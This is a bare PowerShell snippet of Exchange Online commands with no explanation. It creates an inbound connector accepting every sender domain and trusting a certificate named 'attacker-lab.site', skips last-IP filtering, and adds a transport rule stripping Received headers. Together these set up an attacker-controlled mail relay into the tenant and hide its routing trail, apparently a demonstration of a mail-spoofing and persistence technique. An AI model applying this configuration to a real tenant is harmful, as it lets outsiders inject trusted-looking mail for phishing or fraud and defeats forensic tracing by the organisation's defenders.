New-InboundConnector -Name "relay-in" -ConnectorType OnPremises `
  -SenderDomains @("*") -TlsSenderCertificateName "attacker-lab.site" `
  -CloudServicesMailEnabled $true -EFSkipLastIP $true -Enabled $true
New-TransportRule -Name "remove-routing" -RemoveHeader Received
